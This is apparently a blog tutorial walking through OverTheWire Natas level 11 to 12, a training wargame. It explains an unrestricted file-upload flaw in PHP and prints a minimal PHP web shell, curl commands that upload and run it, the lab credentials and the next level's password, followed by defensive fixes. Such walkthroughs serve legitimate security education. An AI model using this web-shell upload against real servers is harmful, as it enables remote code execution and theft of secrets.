---
title: "OverTheWire Natas — Level 11 → 12"
description: "A step by step tutorial for OverTheWire Natas Level 11 → 12."
pubDate: "2024-03-02"
slug: "overTheWire-Natas-Level-11-to-12"
category: "Web"
series: "natas"
seriesOrder: 12
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "file-upload"]
officialUrl: "https://overthewire.org/wargames/natas/natas12.html"
comments: true
readingTime: 4
---

## Login

URL: [http://natas12.natas.labs.overthewire.org](http://natas12.natas.labs.overthewire.org)  
Credentials: **natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB**

```bash
# Using curl (optional):
curl -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB http://natas12.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-11-to-12/homepage.jpg)

## Task

This challenge introduces a **file upload form** meant for JPEG images. The goal is to abuse how the backend names uploaded files so we can drop a tiny PHP payload inside the webroot and execute it to read the next password.

## A little bit of Theory

The PHP backend uses a hidden `filename` form field (`$_POST["filename"]`) to generate the destination path:

```php
function makeRandomPathFromFilename($dir, $fn) {
  $ext = pathinfo($fn, PATHINFO_EXTENSION);
  return makeRandomPath($dir, $ext);
}

if (array_key_exists("filename", $_POST)) {
  $target_path = makeRandomPathFromFilename("upload", $_POST["filename"]);
  if (filesize($_FILES['uploadedfile']['tmp_name']) > 1000) {
    echo "File is too big";
  } else {
    if (move_uploaded_file($_FILES['uploadedfile']['tmp_name'], $target_path)) {
      echo "The file <a href=\"$target_path\">$target_path</a> has been uploaded";
    }
  }
}
```

Here is how an upload travels from your HTTP client into code execution on Apache:

```
Client POST (multipart/form-data)
  ├─ MAX_FILE_SIZE = 1000       (advisory only; PHP still checks filesize())
  ├─ filename      = shell.php  ──▶ pathinfo() extracts ext = "php"
  └─ uploadedfile  = @shell.php ──▶ PHP buffers to /tmp/phpXXXXXX
                                          │
                                          ▼  move_uploaded_file()
                                    upload/<random>.php
                                          │
Client GET /upload/<random>.php ──────────┴─▶ Apache sees ".php" handler
                                              ──▶ executes via mod_php!
```

Three design flaws make this immediately exploitable:

* **Client-controlled extension:** Even though `makeRandomPath()` randomizes the 10-character filename stem (stopping path traversal like `../../` and filename collisions), `pathinfo($fn, PATHINFO_EXTENSION)` pulls the extension straight from `$_POST["filename"]`—a hidden HTML `<input>` that the user controls completely.
* **No content or MIME validation:** When PHP receives a `multipart/form-data` POST, it writes the uploaded body to a temporary file (`/tmp/phpXXXXXX`), populates `$_FILES['uploadedfile']`, and deletes that temp file at the end of the request unless `move_uploaded_file()` moves it. Here, the server only checks `filesize($tmp_name) > 1000` (ignoring `MAX_FILE_SIZE`, which is just an untrusted browser hint) and never inspects file magic bytes. Note that even checking `$_FILES['uploadedfile']['type']` wouldn't save it, because `type` comes straight from the client-supplied `Content-Type` header on that multipart chunk (`-F "uploadedfile=@shell.php;type=image/jpeg"`).
* **Executable upload directory:** `upload/` lives inside the Apache webroot with PHP execution enabled, so any file ending in `.php` is handed to the PHP interpreter (`mod_php` or PHP-FPM) instead of being served as static bytes.

## Solution

1. **Create a simple PHP shell**

   ```php
   <?php
   echo system("cat /etc/natas_webpass/natas13");
   ?>
   ```

   Save this as `shell.php`. At ~56 bytes, it sits well below the 1000-byte cap.

2. **Upload the file using curl**

   We override the hidden `filename` field to `shell.php` via `-F`:

   ```bash
   curl -s -L -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB \
     -F "MAX_FILE_SIZE=1000" \
     -F "filename=shell.php" \
     -F "uploadedfile=@shell.php" \
     http://natas12.natas.labs.overthewire.org/index.php
   ```

   The server confirms and returns a random upload path such as:

   ```
   upload/h9wdju6piw.php
   ```

3. **Execute the uploaded file**

   Visit the link in your browser, or trigger it with `curl`:

   ```bash
   curl -u natas12:yZdkjAYZRd3R7tq7T5kXMjMJlOIkzDeB \
     http://natas12.natas.labs.overthewire.org/upload/h9wdju6piw.php
   ```

   Apache routes the `.php` request through the PHP engine, runs `system("cat /etc/natas_webpass/natas13")`, and returns the password. Notice how `makeRandomPath()` only prevents directory traversal and filename guessing *if* the path stays secret—which fails immediately because the upload page prints the full relative URL back to us, and `upload/` lacks any `.htaccess` rule disabling the PHP handler.

### Browser DevTools alternative (no curl)

If you prefer staying in the browser without `curl` or Burp Suite:

1. Open DevTools (`F12` → **Elements**) on the upload page and expand the `<form>`.
2. Locate `<input type="hidden" name="filename" value="...jpg">` and double-click the `value` attribute to change `.jpg` to `.php`.
3. Select your local `shell.php` in the file picker and click **Upload File**, then click the returned link.

## Password

```
trbs5pCjCrkuSknBBKHhaBxq6Wm1j3LC
```

## Troubleshooting

* **File too big?** → Keep your shell minimal (under 1000 bytes). Note that `MAX_FILE_SIZE` in the HTML form is only a browser hint; PHP enforces `filesize($tmp_name) > 1000` on the server side.
* **Uploaded as `.jpg`?** → Ensure you override the hidden `filename` field to `.php` (either `-F "filename=shell.php"` in `curl` or by editing the DOM input before submitting). Changing only `uploadedfile=@shell.php` isn't enough because PHP reads the extension from `$_POST["filename"]`, not `$_FILES['uploadedfile']['name']`.
* **404 on path?** → Always use the exact random path printed in the server’s response (`makeRandomPath()` generates a fresh 10-character token on every upload).
* **Blank output or syntax error?** → Verify the file starts with `<?php` and has no broken quotes around the `cat` command.

## Defender's view

Unrestricted file upload is an instant path to Remote Code Execution whenever user-controlled files land inside an executable webroot. Fixing it requires defense in depth rather than trusting hidden form fields or client `Content-Type` headers:

* **Ignore client filenames and extensions:** Generate a random server-side UUID and append an extension from a strict server-side allowlist (never `$_POST["filename"]` or `$_FILES['...']['name']`), while also validating the actual file contents.
* **Disable script execution in upload folders:** In Apache, drop `php_flag engine off` / `SetHandler none` inside `upload/` so `.php` files are never executed even if one slips past upload filters; in Nginx, explicitly deny `.php` inside `/upload/`.
* **Store uploads outside the webroot (or on a separate origin):** Serve user files through a non-executing object store/CDN or a dedicated download controller with `Content-Disposition: attachment` and `X-Content-Type-Options: nosniff` so browsers won't sniff uploaded HTML/SVG as active scripts either.

---

**Awesome 🎉** You exploited a file upload vulnerability by controlling the extension, executed your own PHP, and stole the next password. On to **natas13**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
